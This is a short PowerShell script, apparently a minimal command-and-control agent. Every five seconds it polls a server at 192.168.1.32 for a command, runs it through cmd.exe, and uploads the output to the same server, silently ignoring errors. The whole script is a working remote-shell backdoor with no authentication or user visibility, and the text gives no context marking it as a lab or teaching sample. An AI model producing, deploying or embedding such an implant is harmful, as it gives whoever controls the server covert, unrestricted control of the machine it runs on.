$base = "http://192.168.1.32:3001/api/win7"
$wc = New-Object Net.WebClient

while ($true) {
  try {
    $json = $wc.DownloadString("$base/cmd")
    $m = [regex]::Match($json, '"cmd"\s*:\s*"((?:[^"\\]|\\.)*)"')
    if ($m.Success) {
      $cmd = $m.Groups[1].Value
      $cmd = $cmd.Replace('\"', '"').Replace('\\', '\')
      if ($cmd.Length -gt 0) {
        $out = & cmd.exe /c $cmd 2>&1 | Out-String
        $wc.Headers.Add("Content-Type", "text/plain; charset=utf-8")
        $null = $wc.UploadString("$base/result", "POST", $out)
      }
    }
  } catch {
  }
  Start-Sleep -Seconds 5
}
